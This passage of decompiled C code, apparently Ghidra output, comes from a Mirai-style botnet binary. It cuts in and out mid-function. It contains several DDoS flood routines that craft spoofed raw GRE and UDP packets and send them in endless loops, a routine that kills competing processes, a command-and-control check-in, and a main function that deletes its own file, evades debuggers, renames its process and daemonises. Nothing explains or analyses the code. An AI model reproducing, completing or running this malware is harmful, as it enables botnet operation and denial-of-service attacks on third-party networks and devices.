          if (cVar7 != '\0') {
            rand_str(uVar23,iVar15);
          }
          *(undefined2 *)((int)pvVar18 + 10) = 0;
          uVar9 = checksum_generic(pvVar18,0x14);
          *(undefined2 *)((int)pvVar18 + 10) = uVar9;
          *(undefined2 *)((int)pvVar18 + 0x30) = 0;
          uVar9 = checksum_generic((int)pvVar18 + 0x26,0x14);
          *(undefined2 *)((int)pvVar18 + 0x30) = uVar9;
          *(undefined2 *)((int)pvVar18 + 0x40) = 0;
          uVar9 = checksum_tcpudp((int)pvVar18 + 0x26,(int)pvVar18 + 0x3a,
                                  *(undefined2 *)((int)pvVar18 + 0x3e),local_484);
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)((int)pvVar18 + 0x40) = uVar9;
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)pvVar18 + 0x10);
          *(undefined2 *)(local_2c[0] * 0x18 + param_2) = 2;
          __addr->sa_data[0] = '\0';
          __addr->sa_data[1] = '\0';
          sendto(__fd,pvVar18,local_480,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_ovhrhex @ 0000d020 ----

void attack_method_ovhrhex(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  byte bVar4;
  byte bVar5;
  char cVar6;
  char cVar7;
  char cVar8;
  undefined2 uVar9;
  short sVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int __fd;
  int iVar17;
  void *pvVar18;
  int iVar19;
  undefined4 uVar20;
  undefined4 extraout_r3;
  byte *pbVar21;
  ushort uVar22;
  sockaddr *__addr;
  bool bVar23;
  size_t local_484;
  undefined4 *local_480;
  int local_47c;
  undefined4 auStack_42c [256];
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar4 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar5 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar6 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar7 = attack_get_opt_int(param_3,param_4,1,1);
  cVar8 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar16 = attack_get_opt_int(param_3,param_4,0x14,*DAT_0000d6a4);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar17 != -1) {
      uVar1 = uVar13 & 0xffff;
      uVar2 = uVar14 & 0xffff;
      local_2c[0] = 0;
      uVar3 = uVar12 & 0xffff;
      if (param_1 != 0) {
        iVar17 = iVar15 * 0x10000;
        do {
          iVar19 = local_2c[0];
          pvVar18 = calloc(0x5e6,4);
          *(void **)((int)pvVar11 + iVar19 * 4) = pvVar18;
          pbVar21 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar21 = *pbVar21 & 0x4f | 0x40;
          *pbVar21 = *pbVar21 & 0xf5 | 5;
          pbVar21[1] = bVar4;
          pbVar21[8] = bVar5;
          bVar23 = cVar6 != '\0';
          if (bVar23) {
            pbVar21[6] = 0x40;
            pbVar21[7] = 0;
          }
          *(ushort *)(pbVar21 + 4) = (ushort)((uVar3 << 0x18) >> 0x10) | (ushort)(byte)(uVar12 >> 8)
          ;
          pbVar21[9] = 0x2f;
          *(ushort *)(pbVar21 + 2) =
               (ushort)((uint)((iVar17 + 0x340000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar17 + 0x340000) >> 0x18);
          pbVar21[0x16] = 8;
          pbVar21[0x17] = 0;
          *(int *)(pbVar21 + 0xc) = iVar16;
          uVar20 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          pbVar21[0x18] = pbVar21[0x18] & 0x4f | 0x40;
          pbVar21[0x18] = pbVar21[0x18] & 0xf5 | 5;
          pbVar21[0x19] = bVar4;
          *(undefined4 *)(pbVar21 + 0x10) = uVar20;
          *(ushort *)(pbVar21 + 0x1c) =
               (ushort)((~uVar3 << 0x18) >> 0x10) | (ushort)(byte)(~uVar3 >> 8);
          *(ushort *)(pbVar21 + 0x1a) =
               (ushort)((uint)(iVar17 + 0x1c0000) >> 8) |
               (ushort)(byte)((uint)(iVar17 + 0x1c0000) >> 0x18);
          uVar22 = (ushort)bVar4;
          if (bVar23) {
            uVar22 = 0x40;
          }
          pbVar21[0x20] = bVar5;
          if (bVar23) {
            *(ushort *)(pbVar21 + 0x1e) = uVar22;
          }
          pbVar21[0x21] = 0x11;
          iVar19 = rand_next();
          if (cVar8 == '\0') {
            *(uint *)(pbVar21 + 0x28) = ~(iVar19 - 0x400U);
          }
          else {
            *(undefined4 *)(pbVar21 + 0x28) = *(undefined4 *)(pbVar21 + 0x10);
          }
          *(int *)(pbVar21 + 0x24) = iVar19;
          local_2c[0] = local_2c[0] + 1;
          *(ushort *)(pbVar21 + 0x30) =
               (ushort)((uint)((iVar17 + 0x80000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar17 + 0x80000) >> 0x18);
          *(ushort *)(pbVar21 + 0x2c) =
               (ushort)((uVar1 << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(ushort *)(pbVar21 + 0x2e) =
               (ushort)((uVar2 << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
          local_47c = iVar15 + 8;
          local_480 = auStack_42c;
          local_484 = iVar15 + 0x34;
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          pvVar18 = *(void **)((int)pvVar11 + local_2c[0] * 4);
          memcpy(local_480,DAT_0000d6a8,0x400);
          iVar17 = rand();
          iVar19 = local_2c[0] * 0x18 + param_2;
          iVar17 = local_2c[iVar17 % 0x100 + -0x100];
          if (*(byte *)(iVar19 + 0x14) < 0x20) {
            uVar13 = *(uint *)(iVar19 + 0x10);
            uVar12 = rand_next();
            uVar12 = (uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                     uVar13 << 0x18) + (uVar12 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
            *(uint *)((int)pvVar18 + 0x10) =
                 uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                 uVar12 * 0x1000000;
            if (iVar16 != -1) goto LAB_0000d478;
LAB_0000d5d0:
            uVar20 = rand_next();
            *(undefined4 *)((int)pvVar18 + 0xc) = uVar20;
            if (uVar3 != 0xffff) goto LAB_0000d488;
LAB_0000d5e8:
            sVar10 = rand_next();
            *(short *)((int)pvVar18 + 4) = sVar10;
            *(ushort *)((int)pvVar18 + 0x1c) = ~(sVar10 - 1000U);
            if (uVar1 != 0xffff) goto LAB_0000d494;
LAB_0000d610:
            uVar9 = rand_next();
            *(undefined2 *)((int)pvVar18 + 0x2c) = uVar9;
            if (uVar2 != 0xffff) goto LAB_0000d4a0;
LAB_0000d624:
            uVar9 = rand_next();
            uVar20 = extraout_r3;
            if (cVar8 != '\0') {
              uVar20 = *(undefined4 *)((int)pvVar18 + 0x10);
            }
            *(undefined2 *)((int)pvVar18 + 0x2e) = uVar9;
            if (cVar8 == '\0') goto LAB_0000d640;
            *(undefined4 *)((int)pvVar18 + 0x28) = uVar20;
          }
          else {
            if (iVar16 == -1) goto LAB_0000d5d0;
LAB_0000d478:
            if (uVar3 == 0xffff) goto LAB_0000d5e8;
LAB_0000d488:
            if (uVar1 == 0xffff) goto LAB_0000d610;
LAB_0000d494:
            if (uVar2 == 0xffff) goto LAB_0000d624;
LAB_0000d4a0:
            if (cVar8 == '\0') {
LAB_0000d640:
              uVar20 = rand_next();
              *(undefined4 *)((int)pvVar18 + 0x28) = uVar20;
            }
            else {
              *(undefined4 *)((int)pvVar18 + 0x28) = *(undefined4 *)((int)pvVar18 + 0x10);
            }
          }
          if (cVar7 != '\0') {
            rand_str(iVar17,iVar15);
          }
          *(undefined2 *)((int)pvVar18 + 10) = 0;
          uVar9 = checksum_generic(pvVar18,0x14);
          *(undefined2 *)((int)pvVar18 + 10) = uVar9;
          *(undefined2 *)((int)pvVar18 + 0x22) = 0;
          uVar9 = checksum_generic((int)pvVar18 + 0x18,0x14);
          *(undefined2 *)((int)pvVar18 + 0x22) = uVar9;
          *(undefined2 *)((int)pvVar18 + 0x32) = 0;
          uVar9 = checksum_tcpudp((int)pvVar18 + 0x18,(int)pvVar18 + 0x2c,
                                  *(undefined2 *)((int)pvVar18 + 0x30),local_47c);
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)((int)pvVar18 + 0x32) = uVar9;
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)pvVar18 + 0x10);
          *(undefined2 *)(local_2c[0] * 0x18 + param_2) = 2;
          __addr->sa_data[0] = '\0';
          __addr->sa_data[1] = '\0';
          sendto(__fd,pvVar18,local_484,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_std @ 0000d6ac ----

void attack_method_std(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  undefined2 uVar3;
  void *pvVar4;
  void *pvVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  void *pvVar9;
  uint extraout_r2;
  uint uVar10;
  sockaddr *__addr;
  size_t sVar11;
  bool bVar12;
  ushort local_44;
  int local_40;
  int local_3c;
  sockaddr local_38;
  
  pvVar4 = calloc(param_1,4);
  pvVar5 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  bVar12 = (uVar6 & 0xffff) != 0xffff;
  uVar10 = extraout_r2;
  if (bVar12) {
    uVar10 = uVar6 & 0xff;
  }
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  if (bVar12) {
    local_44 = (ushort)(byte)(uVar6 >> 8) | (ushort)(uVar10 << 8);
  }
  else {
    local_44 = rand_next();
  }
  if (param_1 != 0) {
    sVar11 = 0;
    local_40 = 0;
    local_3c = 0;
    do {
      rand();
      pvVar9 = calloc(0xffff,1);
      *(void **)(local_40 + (int)pvVar4) = pvVar9;
      if (uVar2 == 0xffff) {
        uVar3 = rand_next();
        *(undefined2 *)(param_2 + local_3c + 2) = uVar3;
      }
      else {
        *(ushort *)(param_2 + local_3c + 2) = uVar2 >> 8 | uVar2 << 8;
      }
      __addr = (sockaddr *)(param_2 + local_3c);
      local_3c = local_3c + 0x18;
      iVar8 = socket(2,2,0);
      sVar11 = sVar11 + 1;
      *(int *)(local_40 + (int)pvVar5) = iVar8;
      if (iVar8 == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = local_44;
      local_38.sa_family = 2;
      bind(iVar8,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar6._0_2_ = __addr[1].sa_family;
        uVar6._2_1_ = __addr[1].sa_data[0];
        uVar6._3_1_ = __addr[1].sa_data[1];
        uVar10 = rand_next();
        uVar10 = (uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 << 0x18) +
                 (uVar10 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 | uVar10 * 0x1000000
        ;
      }
      connect(*(int *)(local_40 + (int)pvVar5),__addr,0x10);
      local_40 = local_40 + 4;
    } while (sVar11 != param_1);
  }
  do {
    for (iVar8 = 0; iVar8 < (int)param_1; iVar8 = iVar8 + 1) {
      pvVar9 = *(void **)((int)pvVar4 + iVar8 * 4);
      if (cVar1 != '\0') {
        rand_str(pvVar9,uVar7 & 0xffff);
      }
      send(*(int *)((int)pvVar5 + iVar8 * 4),pvVar9,uVar7 & 0xffff,0x4000);
    }
  } while( true );
}

// ---- attack_method_udprape @ 0000d964 ----

void attack_method_udprape(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined2 uVar2;
  undefined2 uVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  void *pvVar22;
  void *pvVar23;
  uint uVar24;
  void *pvVar25;
  char *__s;
  sockaddr *__addr;
  size_t sVar26;
  bool bVar27;
  int local_90 [4];
  undefined4 local_80;
  int local_7c;
  int local_78;
  undefined4 local_74;
  undefined4 local_70;
  undefined4 local_6c;
  undefined4 local_68;
  undefined4 local_64;
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  sockaddr local_38;
  
  iVar4 = random_hex();
  iVar5 = random_hex();
  uVar6 = random_hex();
  iVar7 = random_hex();
  iVar8 = random_hex();
  iVar9 = random_hex();
  iVar10 = random_hex();
  iVar11 = random_hex();
  iVar12 = random_hex();
  iVar13 = random_hex();
  iVar14 = random_hex();
  iVar15 = random_hex();
  iVar16 = random_hex();
  iVar17 = random_hex();
  iVar18 = random_hex();
  iVar19 = random_hex();
  iVar20 = random_hex();
  iVar21 = random_hex();
  local_90[1] = iVar5 + iVar4 + DAT_0000dd5c;
  local_90[0] = DAT_0000dd60;
  local_78 = iVar9 + iVar8 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17 +
             iVar18 + iVar19 + iVar20 + iVar21 + DAT_0000dd64;
  local_90[3] = DAT_0000dd68;
  local_80 = DAT_0000dd6c;
  local_74 = DAT_0000dd70;
  local_70 = DAT_0000dd74;
  local_6c = DAT_0000dd78;
  local_68 = DAT_0000dd7c;
  local_64 = DAT_0000dd80;
  local_60 = DAT_0000dd84;
  local_5c = DAT_0000dd88;
  local_58 = DAT_0000dd8c;
  local_54 = DAT_0000dd90;
  local_50 = DAT_0000dd94;
  local_4c = DAT_0000dd98;
  local_48 = DAT_0000dd9c;
  local_44 = DAT_0000dda0;
  local_90[2] = iVar7 + uVar6 + DAT_0000dda4;
  local_7c = DAT_0000dda4;
  local_40 = DAT_0000dda8;
  local_3c = DAT_0000ddac;
  pvVar22 = calloc(param_1,4);
  pvVar23 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar24 = attack_get_opt_int(param_3,param_4,6,0xffff);
  attack_get_opt_int(param_3,param_4,0,0x400);
  attack_get_opt_int(param_3,param_4,1,1);
  bVar27 = (uVar24 & 0xffff) != 0xffff;
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  if (bVar27) {
    uVar6 = (uVar24 << 0x10) >> 0x18 | (uVar24 & 0xff) << 8;
  }
  uVar2 = (undefined2)uVar6;
  if (!bVar27) {
    uVar2 = rand_next();
  }
  if (param_1 != 0) {
    sVar26 = 0;
    iVar5 = 0;
    iVar4 = 0;
    do {
      pvVar25 = calloc(0xffff,1);
      *(void **)(iVar5 + (int)pvVar22) = pvVar25;
      if (uVar1 == 0xffff) {
        uVar3 = rand_next();
        *(undefined2 *)(param_2 + iVar4 + 2) = uVar3;
      }
      else {
        *(ushort *)(param_2 + iVar4 + 2) = uVar1 >> 8 | uVar1 << 8;
      }
      __addr = (sockaddr *)(param_2 + iVar4);
      iVar7 = socket(2,2,0);
      sVar26 = sVar26 + 1;
      iVar4 = iVar4 + 0x18;
      *(int *)(iVar5 + (int)pvVar23) = iVar7;
      if (iVar7 == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = uVar2;
      local_38.sa_family = 2;
      bind(iVar7,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar24._0_2_ = __addr[1].sa_family;
        uVar24._2_1_ = __addr[1].sa_data[0];
        uVar24._3_1_ = __addr[1].sa_data[1];
        uVar6 = rand_next();
        uVar6 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 | uVar24 << 0x18
                ) + (uVar6 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 * 0x1000000;
      }
      connect(*(int *)(iVar5 + (int)pvVar23),__addr,0x10);
      iVar5 = iVar5 + 4;
    } while (sVar26 != param_1);
  }
  do {
    for (iVar4 = 0; iVar4 < (int)param_1; iVar4 = iVar4 + 1) {
      __s = (char *)local_90[iVar4];
      sVar26 = strlen(__s);
      send(*(int *)((int)pvVar23 + iVar4 * 4),__s,sVar26 + 1,0x4000);
    }
  } while( true );
}

// ---- attack_udp_push @ 0000ddb0 ----

void attack_udp_push(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  char cVar4;
  undefined2 uVar5;
  void *pvVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  int __fd;
  int iVar12;
  void *pvVar13;
  byte *pbVar14;
  uint uVar15;
  undefined4 uVar16;
  int iVar17;
  uint uVar18;
  int iVar19;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar6 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  iVar11 = attack_get_opt_int(param_3,param_4,0x14,*DAT_0000e280);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar12 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar12 != -1) {
      uVar10 = uVar10 & 0xffff;
      if (0x5b3 < uVar10) {
        uVar10 = 0x5b4;
      }
      local_2c[0] = 0;
      uVar15 = 0;
      if (param_1 == 0) {
        uVar15 = uVar10;
      }
      if (param_1 == 0) {
        iVar12 = uVar15 + 8;
      }
      else {
        iVar12 = uVar10 + 8;
        do {
          iVar17 = local_2c[0];
          pvVar13 = calloc(0x5e6,1);
          *(void **)((int)pvVar6 + iVar17 * 4) = pvVar13;
          pbVar14 = *(byte **)((int)pvVar6 + local_2c[0] * 4);
          *pbVar14 = *pbVar14 & 0x4f | 0x40;
          *pbVar14 = *pbVar14 & 0xf5 | 5;
          iVar17 = local_2c[0] + 1;
          pbVar14[1] = bVar1;
          pbVar14[8] = bVar2;
          if (cVar3 != '\0') {
            pbVar14[6] = 0x40;
            pbVar14[7] = 0;
          }
          pbVar14[9] = 0x11;
          *(ushort *)(pbVar14 + 2) =
               (ushort)((uVar10 + 0x1c) * 0x1000000 >> 0x10) |
               (ushort)(byte)((uVar10 + 0x1c) * 0x10000 >> 0x18);
          *(int *)(pbVar14 + 0xc) = iVar11;
          uVar16 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar14 + 4) =
               (ushort)(((uVar7 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar7 >> 8);
          *(undefined4 *)(pbVar14 + 0x10) = uVar16;
          *(ushort *)(pbVar14 + 0x14) =
               (ushort)(((uVar8 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar8 >> 8);
          *(ushort *)(pbVar14 + 0x18) =
               (ushort)((uint)(iVar12 * 0x1000000) >> 0x10) |
               (ushort)(byte)((uint)(iVar12 * 0x10000) >> 0x18);
          *(ushort *)(pbVar14 + 0x16) =
               (ushort)(((uVar9 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar9 >> 8);
          local_2c[0] = iVar17;
        } while (iVar17 < (int)param_1);
      }
      iVar17 = 500;
      do {
        do {
          local_2c[0] = 0;
          iVar19 = iVar17;
        } while (param_1 == 0);
        do {
          iVar17 = local_2c[0] * 0x18 + param_2;
          pvVar13 = *(void **)((int)pvVar6 + local_2c[0] * 4);
          if (*(byte *)(iVar17 + 0x14) < 0x20) {
            uVar18 = *(uint *)(iVar17 + 0x10);
            uVar15 = rand_next();
            uVar15 = (uVar18 >> 0x18 | (uVar18 & 0xff0000) >> 8 | (uVar18 & 0xff00) << 8 |
                     uVar18 << 0x18) + (uVar15 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
            *(uint *)((int)pvVar13 + 0x10) =
                 uVar15 >> 0x18 | (uVar15 & 0xff0000) >> 8 | (uVar15 & 0xff00) << 8 |
                 uVar15 * 0x1000000;
          }
          if (iVar11 == -1) {
            uVar16 = rand_next();
            *(undefined4 *)((int)pvVar13 + 0xc) = uVar16;
          }
          if ((uVar7 & 0xffff) == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)pvVar13 + 4) = uVar5;
          }
          if ((uVar8 & 0xffff) == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)pvVar13 + 0x14) = uVar5;
          }
          if ((uVar9 & 0xffff) == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)pvVar13 + 0x16) = uVar5;
          }
          if (cVar4 != '\0') {
            rand_alphastr((int)pvVar13 + 0x1c,uVar10);
          }
          *(undefined2 *)((int)pvVar13 + 10) = 0;
          uVar5 = checksum_generic(pvVar13,0x14);
          *(undefined2 *)((int)pvVar13 + 10) = uVar5;
          *(undefined2 *)((int)pvVar13 + 0x1a) = 0;
          uVar5 = checksum_tcpudp(pvVar13,(int)pvVar13 + 0x14,*(undefined2 *)((int)pvVar13 + 0x18),
                                  iVar12);
          *(undefined2 *)((int)pvVar13 + 0x1a) = uVar5;
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          iVar17 = iVar19 + 1;
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar13 + 0x16);
          sendto(__fd,pvVar13,iVar19 + 0x1d,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
          iVar19 = iVar17;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- duck_killer @ 0000e518 ----

void duck_killer(void)

{
  undefined4 *puVar1;
  DIR *pDVar2;
  dirent *pdVar3;
  int iVar4;
  int iVar5;
  
  pDVar2 = opendir(DAT_0000e5ac);
  puVar1 = DAT_0000e5b0;
  *DAT_0000e5b0 = pDVar2;
  do {
    pdVar3 = readdir((DIR *)*puVar1);
    while( true ) {
      if (pdVar3 == (dirent *)0x0) {
        closedir((DIR *)*DAT_0000e5b0);
        return;
      }
      iVar4 = check_cmdline(pdVar3->d_name);
      if (iVar4 != 0) break;
      iVar4 = atoi(pdVar3->d_name);
      iVar5 = *DAT_0000e5b4;
      *DAT_0000e5b8 = iVar4;
      if (iVar4 == iVar5) break;
      kill(iVar4,9);
      pdVar3 = readdir((DIR *)*puVar1);
    }
  } while( true );
}

// ---- teardown_connection @ 0000e648 ----

void teardown_connection(void)

{
  int *piVar1;
  
  piVar1 = DAT_0000e674;
  if (*DAT_0000e674 != -1) {
    close(*DAT_0000e674);
  }
  *piVar1 = -1;
  sleep(1);
  return;
}

// ---- main_verify_cnc @ 0000e72c ----

void main_verify_cnc(undefined4 param_1,byte param_2)

{
  byte local_39 [5];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  
  local_14 = 0;
  local_34 = 0;
  local_30 = 0;
  local_2c = 0;
  local_28 = 0;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  local_39[0] = param_2;
  util_memcpy(&local_34,DAT_0000e7bc,4);
  util_memcpy(&local_30,local_39,1);
  util_strcpy((int)&local_30 + 1,param_1);
  send(*DAT_0000e7c0,&local_34,local_39[0] + 5,0x4000);
  return;
}

// ---- main @ 0000e7c4 ----

undefined4 main(int param_1,undefined4 *param_2)

{
  sockaddr *psVar1;
  uint *puVar2;
  uint *puVar3;
  uint *puVar4;
  char *pcVar5;
  char cVar6;
  undefined4 uVar7;
  int iVar8;
  int iVar9;
  void *__buf;
  __pid_t _Var10;
  uint uVar11;
  uint uVar12;
  int *piVar13;
  ssize_t sVar14;
  int extraout_r1;
  undefined4 uVar15;
  undefined1 auStack_59c [1024];
  fd_set local_19c;
  fd_set local_11c;
  undefined1 auStack_9c [32];
  undefined1 auStack_7c [32];
  undefined4 local_5c;
  undefined1 local_58;
  undefined1 local_57;
  void *local_54;
  undefined1 local_50;
  undefined4 local_4c;
  timeval local_48;
  timeval tStack_40;
  socklen_t local_38;
  ulong local_34;
  size_t local_30;
  ushort local_2a [3];
  
  unlink((char *)*param_2);
  local_30 = 0;
  sigemptyset((sigset_t *)&tStack_40);
  sigaddset((sigset_t *)&tStack_40,2);
  sigprocmask(0,(sigset_t *)&tStack_40,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,DAT_0000ee8c);
  ensure();
  psVar1 = DAT_0000ee90;
  *(undefined4 *)(DAT_0000ee90->sa_data + 2) = DAT_0000ee94;
  psVar1->sa_data[0] = '\x16';
  psVar1->sa_data[1] = -8;
  psVar1->sa_family = 2;
  table_init();
  anti_gdb_entry(0);
  util_zero(auStack_7c,0x20);
  if ((param_1 == 2) && (iVar8 = util_strlen(param_2[1]), iVar8 < 0x20)) {
    util_strcpy(auStack_7c,param_2[1]);
    uVar15 = param_2[1];
    uVar7 = util_strlen(uVar15);
    util_zero(uVar15,uVar7);
  }
  util_strcpy(*param_2,DAT_0000ee98);
  prctl(0xf,DAT_0000ee98);
  rand_init();
  uVar7 = rand_next();
  iVar8 = util_strlen(*param_2);
  iVar9 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar7,0x14 - iVar8);
  rand_alphastr(auStack_9c,iVar9 + extraout_r1);
  auStack_9c[iVar9 + extraout_r1] = 0;
  prctl(0xf,DAT_0000ee9c);
  table_unlock_val(1);
  __buf = (void *)table_retrieve_val(1,&local_30);
  write(1,__buf,local_30);
  write(1,DAT_0000eea0,1);
  table_lock_val(1);
  _Var10 = fork();
  if (0 < _Var10) {
    return 0;
  }
  setsid();
  close(0);
  close(1);
  close(2);
  attack_init();
  killer_init();
  pcVar5 = DAT_0000eeac;
  puVar3 = DAT_0000eea8;
  puVar2 = DAT_0000eea4;
LAB_0000e9d0:
  while( true ) {
    do {
      puVar4 = DAT_0000eea8;
      local_11c.fds_bits[0] = 0;
      iVar8 = 4;
      do {
        iVar9 = iVar8;
        *(undefined4 *)((int)local_11c.fds_bits + iVar9) = 0;
        iVar8 = iVar9 + 4;
      } while (iVar9 + 4 != 0x80);
      local_19c.fds_bits[0] = 0;
      iVar9 = iVar9 + -0x78;
      do {
        *(undefined4 *)((int)local_19c.fds_bits + iVar9) = 0;
        iVar9 = iVar9 + 4;
      } while (iVar9 != 0x80);
      uVar11 = *puVar2;
      if (uVar11 != 0xffffffff) {
        local_11c.fds_bits[uVar11 >> 5] = local_11c.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
      }
      if (*puVar3 == 0xffffffff) {
        uVar11 = socket(2,1,0);
        *puVar4 = uVar11;
        if (uVar11 != 0xffffffff) {
          uVar12 = fcntl(uVar11,3,0);
          fcntl(uVar11,4,uVar12 | 0x800);
          if ((code *)*DAT_0000eeb8 != (code *)0x0) {
            (*(code *)*DAT_0000eeb8)();
          }
          psVar1 = DAT_0000ee90;
